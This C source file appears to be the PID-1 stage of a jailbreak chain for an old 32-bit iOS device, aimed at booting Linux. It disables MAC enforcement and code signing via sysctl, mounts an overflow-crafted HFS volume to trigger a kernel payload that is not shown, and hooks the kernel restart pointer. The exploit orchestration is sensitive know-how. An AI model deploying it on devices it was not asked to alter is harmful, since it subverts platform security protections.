/* kern_sploit.c — boot-time preparation + Linux handoff trigger
 *
 * Run by the crafted PID-1 (/sbin/launchd) before the real launchd
 * starts services:
 *
 *   1. sysctl relaxations (checked, all three)
 *   2. attach /usr/lib/hfs_mdb to /dev/vn0 (correct vn ioctl ABI)
 *   3. read + validate the Linux images from /kloader (or /usr/lib/n72boot)
 *   4. mode-1 mount("hfs") — the kernel payload stages the images into
 *      owned kernel memory (with a physical overlap guard) and hooks the
 *      PE_halt_restart pointer
 *   5. sync + reboot(2): the kernel shutdown path ends in
 *      (*PE_halt_restart)(kPERestartCPU) = our trampoline, which relocates
 *      the images to the fixed physical windows and enters U-Boot -> Linux
 *   6. images missing / staging refused / picker chose iOS: mode-0 mount
 *      (patches only), restore vnode_enforce, fork/exec `/sbin/n72-picker`
 *      first when valid images are present (exit 1 = Linux, 0/error = iOS)
 *      and hand off directly to `/sbin/punchd` on the iOS path.
 *
 * The mount return value is informational only: the kernel path may
 * report an error for the crafted volume even though the in-memory work
 * completed. The payload's status word is the real success signal.
 */

typedef unsigned int   uint32_t;
typedef unsigned char  uint8_t;
typedef unsigned long  ulong_t;

int     open(const char *, int, ...);
int     close(int);
long    read(int, void *, unsigned long);
int     ioctl(int, unsigned long, void *);
int     mount(const char *, const char *, int, void *);
int     sysctlbyname(const char *, void *, ulong_t *, void *, ulong_t);
int     execve(const char *, char *const[], char *const[]);
int     printf(const char *, ...);
void    _exit(int);
unsigned sleep(unsigned);
void    sync(void);
void   *memset(void *, int, unsigned long);
int     fork(void);
int     waitpid(int, int *, int);
int     kill(int, int);
int     usleep(unsigned int);

#define WNOHANG          1
#define SIGKILL          9
#define WIFEXITED(st)    (((st) & 0x7f) == 0)
#define WEXITSTATUS(st)  (((st) >> 8) & 0xff)

/* XNU 32-bit vn-driver interface (XNU bsd/sys/vnioctl.h): a 12-byte
 * structure { char *vn_file; int vn_size; int vn_control; } and
 * _IOWR('F', n, struct vn_ioctl) == 0xC00C4600 + n. */
struct vn_ioctl {
    char *vn_file;
    int   vn_size;
    int   vn_control;
};
#define VNIOCATTACH 0xC00C4600u
#define VNIOCDETACH 0xC00C4601u

#define HFS_MDB  "/usr/lib/hfs_mdb"
#define VN_DEV   "/dev/vn0"

/* picker/stock handoff */
#define PUNCHD_BIN  "/sbin/punchd"
#define PICKER_BIN  "/sbin/n72-picker"
static char *picker_argv[] = { PICKER_BIN, 0 };

/* image storage roots: system-volume dirs (/var is NOT mounted at PID-1
 * time — the data partition is mounted by a launchd job that only runs
 * after we exec real launchd). /kloader is the primary path;
 * /usr/lib/n72boot is an alternative. */
#define NROOTS   2
static const char *roots[NROOTS] = { "/kloader", "/usr/lib/n72boot" };

/* images and caps (FIT window is 14 MiB physically; the actual image is
 * ~5.7 MiB — cap the buffer at 8 MiB and let the totalsize check bound
 * the real length) */
#define UBOOT_CAP 0x00100000u
#define FIT_CAP   0x00800000u

static uint8_t uboot_buf[UBOOT_CAP];
static uint8_t fit_buf[FIT_CAP];

/* ---- boot request block (read/written by payload.S; fixed VA) ---- */
#define REQ_MAGIC 0x4E37324Bu
#define ST_PENDING 0u
#define ST_DONE    1u
#define ST_FAIL    2u
struct bootreq {
    uint32_t magic;        /* +0  */
    uint32_t mode;         /* +4  0=patch-only 1=stage+arm 2=disarm */
    uint32_t uboot_va;     /* +8  */
    uint32_t uboot_len;    /* +12 */
    uint32_t fit_va;       /* +16 */
    uint32_t fit_len;      /* +20 */
    volatile uint32_t status;  /* +24 payload writes */
    volatile uint32_t err;     /* +28 */
    volatile uint32_t kmem_va; /* +32 */
    volatile uint32_t kmem_len;/* +36 */
    volatile uint32_t saved0;  /* +40 */
    volatile uint32_t armed;   /* +44 */
    volatile uint32_t trace;   /* +48 userspace progress code (payload logs it in DEBUG builds) */
    volatile uint32_t stag_pa; /* +52 staging physical address (contig) */
};
/* The payload addresses these fields by numeric offset (payload.S RQ_*),
 * so pin the layout at compile time. */
_Static_assert(sizeof(struct bootreq) == 56 &&
               __builtin_offsetof(struct bootreq, armed) == 44 &&
               __builtin_offsetof(struct bootreq, trace) == 48 &&
               __builtin_offsetof(struct bootreq, stag_pa) == 52,
               "bootreq layout drifted from payload.S");
/* global (not static): payload.S resolves `_bootreq` at link time */
struct bootreq bootreq = { REQ_MAGIC, 0, 0, 0, 0, 0,
                           ST_PENDING, 0, 0, 0, 0, 0, 0, 0 };

/* trace codes (the payload logs the trace line in DEBUG builds):
 * 1 start, 2 relaxed, 3 vn0 attached, 10 u-boot loaded, 11 u-boot ok,
 * 12 fit ok, 20 arming (mode-1 mount), 21 mount returned, 30 rebooting,
 * 31 REBOOT RETURNED (hook did not hold) */
#define TR_BOOT   1u
#define TR_RELAX  2u
#define TR_VN0    3u
#define TR_ULD    10u
#define TR_UOK    11u
#define TR_FOK    12u
#define TR_ARM    20u
#define TR_ARMED  21u
#define TR_REBOOT 30u
#define TR_RET    31u

static char *stock_argv[]      = { PUNCHD_BIN, 0 };

/* ---------- image loading ---------- */

static long
read_exact(const char *path, uint8_t *buf, unsigned long cap)
{
    int fd = open(path, 0);
    long total = 0;
    long r;
    if (fd < 0) return -1;
    while (total < (long)cap) {
        r = read(fd, buf + total, cap - total);
        if (r < 0) { close(fd); return -1; }
        if (r == 0) { close(fd); return total; }
        total += r;
    }
    r = read(fd, buf, 1);            /* cap reached: must be EOF */
    close(fd);
    return r == 0 ? total : -2;
}

static uint32_t
be32(const uint8_t *p)
{
    return ((uint32_t)p[0] << 24) | ((uint32_t)p[1] << 16) |
           ((uint32_t)p[2] << 8) | (uint32_t)p[3];
}

/* substring search over a loaded image buffer (no libc memcmp) */
static int
contains(const uint8_t *buf, long len, const char *needle)
{
    int n = 0, j;
    long i;
    while (needle[n]) ++n;
    if (n == 0 || len < n) return 0;
    for (i = 0; i + n <= len; ++i) {
        for (j = 0; j < n; ++j)
            if (buf[i + j] != (uint8_t)needle[j])
                break;
        if (j == n) return 1;
    }
    return 0;
}

static int
path_join(char *dst, const char *root, const char *leaf)
{
    int n = 0;
    while (root[n] && n < 248) { dst[n] = root[n]; ++n; }
    dst[n++] = '/';
    for (int i = 0; leaf[i] && n < 255; ++i) dst[n++] = leaf[i];
    dst[n] = 0;
    return n;                         /* bounded to < 256 by construction */
}

/* returns 0 and fills buf/len when the leaf loads */
static int
load_image(const char *leaf, uint8_t *buf, unsigned long cap, long *len)
{
    char path[256];
    long n;
    for (int i = 0; i < NROOTS; ++i) {
        path_join(path, roots[i], leaf);
        n = read_exact(path, buf, cap);
        if (n < 0) continue;
        *len = n;
        return 0;
    }
    return -1;
}

/* Fast header pre-check, called BEFORE fork(): the iOS path must not read
 * (or COW-share) 6.5 MiB of fitImage just to discover the images are absent.
 * Returns 0 only when both headers look valid in one of the roots. */
static int
check_linux_images(void)
{
    char path[256];
    uint8_t hdr[8];
    int fd, i, ok = 0;
    long n;
    uint32_t first, tot;

    for (i = 0; i < NROOTS; ++i) {
        path_join(path, roots[i], "u-boot.bin");
        fd = open(path, 0);
        if (fd < 0) continue;
        n = read(fd, hdr, 4);
        close(fd);
        if (n != 4) continue;
        first = (uint32_t)hdr[0] | ((uint32_t)hdr[1] << 8) |
                ((uint32_t)hdr[2] << 16) | ((uint32_t)hdr[3] << 24);
        if ((first & 0xFF000000u) == 0xEA000000u) { ok = 1; break; }
    }
    if (!ok) return -1;

    ok = 0;
    for (i = 0; i < NROOTS; ++i) {
        path_join(path, roots[i], "fitImage");
        fd = open(path, 0);
        if (fd < 0) continue;
        n = read(fd, hdr, 8);
        close(fd);
        if (n != 8) continue;
        if (!(hdr[0] == 0xD0 && hdr[1] == 0x0D &&
              hdr[2] == 0xFE && hdr[3] == 0xED))
            continue;
        tot = be32(hdr + 4);
        if (tot < 0x100 || tot > FIT_CAP) continue;
        ok = 1;
        break;
    }
    return ok ? 0 : -1;
}

/* Returns 1 ONLY if /sbin/n72-picker exited cleanly with status 1 (Linux).
 * Any error, crash, signal, or 65 s watchdog timeout returns 0 (iOS). */
static int
run_picker(void)
{
    int pid, st = 0, r, i;

    pid = fork();
    if (pid < 0) {
        printf("n72: picker fork failed, defaulting to iOS\n");
        return 0;
    }
    if (pid == 0) {
        execve(PICKER_BIN, picker_argv, 0);
        _exit(0);                   /* never re-enter PID 1 code */
    }
    /* Hard 65 s watchdog (5 s countdown + 60 s interactive idle cap) */
    for (i = 0; i < 650; i++) {
        r = waitpid(pid, &st, WNOHANG);
        if (r == pid) {
            if (WIFEXITED(st) && WEXITSTATUS(st) == 1)
                return 1;
            printf("n72: picker exited st=0x%x -> iOS\n", st);
            return 0;
        }
        if (r < 0) {
            printf("n72: picker waitpid error -> iOS\n");
            return 0;
        }
        usleep(100000);             /* 100 ms */
    }
    printf("n72: picker watchdog expired, killing pid %d -> iOS\n", pid);
    kill(pid, SIGKILL);
    waitpid(pid, &st, 0);
    return 0;
}

/* ---------- vn attach + mount ---------- */

static int
vn_attach(void)
{
    struct vn_ioctl vn;
    int fd = open(VN_DEV, 2 /* O_RDWR */);
    if (fd < 0)
        return -1;
    memset(&vn, 0, sizeof(vn));
    if (ioctl(fd, VNIOCDETACH, &vn) != 0)
        printf("n72: vn0 not attached (ok)\n");
    memset(&vn, 0, sizeof(vn));
    vn.vn_file = (char *)HFS_MDB;
    if (ioctl(fd, VNIOCATTACH, &vn) != 0) {
        close(fd);
        return -1;
    }
    close(fd);                      /* attachment persists across close */
    return 0;
}

/* Tear down the crafted vn0/hfs volume BEFORE sync/reboot: the shutdown
 * path's sync + vfs_unmountall over the overflow-crafted MDB is the prime
 * suspect for the mid-shutdown hang (crumbs proved the hook never fires,
 * and panic-restart would have fired it too — so the kernel deadlocks
 * pre-hook). Unmount /mnt with force, then detach vn0 so nothing
 * references /usr/lib/hfs_mdb anymore. */
/* SYS_unmount = 22 (raw syscall: not in the freestanding libSystem.tbd) */
static void
sys_unmount(const char *path, int flags)
{
    register const char *r0 __asm__("r0") = path;
    register int         r1 __asm__("r1") = flags;
    register int         r12 __asm__("r12") = 22;
    __asm__ volatile(
        "svc 0x80\n"
        : "+r"(r0)
        : "r"(r1), "r"(r12)
        : "cc", "memory");
}

static void
teardown_crafted_volume(void)
{
    struct vn_ioctl vn;
    int fd;

    sys_unmount("/mnt", 0x00080000 /* MNT_FORCE */);
    fd = open(VN_DEV, 2 /* O_RDWR */);
    if (fd >= 0) {
        memset(&vn, 0, sizeof(vn));
        ioctl(fd, VNIOCDETACH, &vn);
        close(fd);
    }
}

/* triggers the kernel payload; the payload reads/writes bootreq */
static void
trigger_mount(void)
{
    uint32_t args[16];
    memset(args, 0, sizeof(args));
    args[0] = (uint32_t)VN_DEV;     /* fspec */
    args[1] = 99;                   /* uid */
    args[2] = 99;                   /* gid */
    args[3] = 0x1C5;                /* mask */
    mount("hfs", "/mnt", 1 /* MNT_RDONLY */, args);
}

/* ---------- handoffs ---------- */

static void
exec_real_launchd(void)
{
    int i;
    for (i = 0; i < 10; i++) {      /* retry; success never returns */
        execve(PUNCHD_BIN, stock_argv, 0);
        sleep(1);
    }
    printf("n72: FAILED, no init executable\n");
    /* never exit PID 1 (the kernel panics); a force-reset re-runs the chain */
    for (;;) sleep(3600);
}

/* the single stock fallback: restore vnode_enforce=1, then launchd directly.
 * IMPORTANT: restore vnode_enforce, NOT cs_validation — leave cs_validation=0
 * (code signing off). Restoring cs_validation=1 re-enables code signing and
 * boot-loops the jailbroken system after launchd. */
static void
boot_stock_relaxed(void)
{
    uint32_t one = 1;
    sysctlbyname("security.mac.vnode_enforce", 0, 0, &one, 4);
    /* the fork()ed picker already ran when images were present; go straight to
     * real launchd so there is no second splash before SpringBoard */
    printf("n72: booting stock directly\n");
    exec_real_launchd();
}

static int
disarm_request(void)                /* mode-2 mount; returns 0 on success */
{
    vn_attach();                    /* best effort: vn0 was detached before
                                     * request_reboot() */
    bootreq.mode = 2;
    bootreq.status = ST_PENDING;
    bootreq.err = 0;
    trigger_mount();
    teardown_crafted_volume();
    printf("n72: disarm status %u err %u\n", bootreq.status, bootreq.err);
    return bootreq.status == ST_DONE ? 0 : -1;
}

/* If the hook may still be live, never hand the system to stock: retry
 * the disarm indefinitely (a stock reboot/panic with a dangling hook
 * would enter the trampoline); if it cannot be verified, freeze here
 * (PID 1 never exits; a force-reset re-runs the chain cleanly since the
 * pointer is volatile). */
static void
disarm_or_freeze(void)
{
    int i;
    for (i = 0; i < 10; i++) {
        if (disarm_request() == 0)
            return;
        sleep(1);
    }
    printf("n72: disarm failed, freezing (force-reset boots stock)\n");
    for (;;) sleep(3600);
}

/* reboot(2): SYS_reboot = 55, RB_AUTOBOOT = 0 (kernel shutdown path
 * ends in (*PE_halt_restart)(kPERestartCPU) = our trampoline) */
static void
request_reboot(void)
{
    __asm__ volatile(
        "mov r0, #0\n"
        "mov r1, #0\n"
        "mov r12, #55\n"
        "svc 0x80\n"
        ::: "r0", "r1", "r12", "cc", "memory");
}

/* ---------- Linux request ---------- */

static int
prepare_linux(void)                 /* fills bootreq for mode 1 */
{
    long ulen = 0, flen = 0;
    uint32_t first, tot;

    if (load_image("u-boot.bin", uboot_buf, UBOOT_CAP, &ulen) != 0) {
        printf("n72: no u-boot\n");
        return -1;
    }
    bootreq.trace = TR_ULD;
    if (ulen < 4 || (ulen & 3) != 0) {
        printf("n72: u-boot bad length %ld\n", ulen);
        return -1;
    }
    /* native little-endian instruction word: bytes BE 00 00 EA read as
     * 0xEA0000BE; the top byte must be the ARM B opcode 0xEA */
    first = (uint32_t)uboot_buf[0] | ((uint32_t)uboot_buf[1] << 8) |
            ((uint32_t)uboot_buf[2] << 16) | ((uint32_t)uboot_buf[3] << 24);
    if ((first & 0xFF000000u) != 0xEA000000u) {
        printf("n72: u-boot head %08x\n", first);
        return -1;
    }
    /* Require an untethered bootcmd (direct bootm 0x09000000 or iminfo-gated
     * unified bootcmd); refuse pure tethered (DFU-first) builds. */
    if (contains(uboot_buf, ulen, "bootcmd=dfu")) {
        printf("n72: u-boot is the tethered (DFU) build — refusing\n");
        return -1;
    }
    if (!contains(uboot_buf, ulen, "bootcmd=bootm 0x09000000") &&
        !contains(uboot_buf, ulen,
                  "bootcmd=if iminfo 0x09000000; then bootm 0x09000000")) {
        printf("n72: u-boot lacks bootm 0x09000000 — refusing\n");
        return -1;
    }
    if (load_image("fitImage", fit_buf, FIT_CAP, &flen) != 0) {
        printf("n72: no fitImage\n");
        return -1;
    }
    if (!(fit_buf[0] == 0xD0 && fit_buf[1] == 0x0D &&
          fit_buf[2] == 0xFE && fit_buf[3] == 0xED)) {
        printf("n72: fit magic bad\n");
        return -1;
    }
    tot = be32(fit_buf + 4);
    if (tot < 0x100 || tot > (uint32_t)flen || (flen & 3) != 0) {
        printf("n72: fit bad size (totalsize %u, len %ld)\n", tot, flen);
        return -1;
    }
    printf("n72: images ok (u-boot %ld, fit %ld)\n", ulen, flen);
    bootreq.trace = TR_FOK;

    bootreq.uboot_va  = (uint32_t)uboot_buf;
    bootreq.uboot_len = (uint32_t)ulen;
    bootreq.fit_va    = (uint32_t)fit_buf;
    bootreq.fit_len   = (uint32_t)flen;
    return 0;
}

static int
arm_request(void)                   /* mode-1 mount + status check */
{
    bootreq.mode = 1;
    bootreq.status = ST_PENDING;
    bootreq.err = 0;
    bootreq.trace = TR_ARM;
    trigger_mount();
    bootreq.trace = TR_ARMED;
    if (bootreq.status != ST_DONE) {
        printf("n72: stage/arm failed (err %u)\n", bootreq.err);
        return -1;
    }
    printf("n72: staged @kva %08x len %x\n", bootreq.kmem_va,
           bootreq.kmem_len);
    return 0;
}

/* ---------- main ---------- */

int
main(void)
{
    uint32_t zero = 0;

    bootreq.trace = TR_BOOT;
    printf("n72: relaxing kernel\n");
    if (sysctlbyname("security.mac.proc_enforce",  0, 0, &zero, 4) != 0)
        printf("n72: proc_enforce relax denied\n");
    if (sysctlbyname("security.mac.vnode_enforce", 0, 0, &zero, 4) != 0)
        printf("n72: vnode_enforce relax denied\n");
    if (sysctlbyname("vm.cs_validation",           0, 0, &zero, 4) != 0)
        printf("n72: cs_validation relax denied\n");
    bootreq.trace = TR_RELAX;

    if (vn_attach() != 0) {
        printf("n72: no vn0\n");
        boot_stock_relaxed();
    }
    bootreq.trace = TR_VN0;

    /* check the Linux images on disk; if headers are valid and the interactive
     * picker selects Linux, stage + reboot. */
    if (check_linux_images() == 0 && run_picker() && prepare_linux() == 0) {
        if (arm_request() == 0) {
            /* reboot handoff: the hook is armed and points PE_halt_restart at
               the trampoline. Tear the crafted vn0/hfs volume down FIRST (the
               shutdown path's sync + vfs_unmountall over the overflow-crafted
               MDB caused mid-shutdown hangs), then reboot(2): the kernel
               shutdown ends in (*PE_halt_restart)(kPERestartCPU) = trampoline,
               which relocates the images and enters U-Boot -> Linux. A reboot
               that returns means the hook did not hold — disarm and fall
               back to stock. */
            bootreq.trace = TR_REBOOT;
            teardown_crafted_volume();
            sync();
            request_reboot();
            /* returned: the trampoline did not take over */
            bootreq.trace = TR_RET;
            disarm_or_freeze();
            /* disarm succeeded — fall through to the stock path */
        }
        /* arm refused: nothing is armed (payload freed/refused);
           fall through to stock iOS. */
    }

    /* stock path: patch-only mount, then real launchd */
    bootreq.mode = 0;
    bootreq.status = ST_PENDING;
    trigger_mount();
    teardown_crafted_volume();
    boot_stock_relaxed();
    return 0;
}
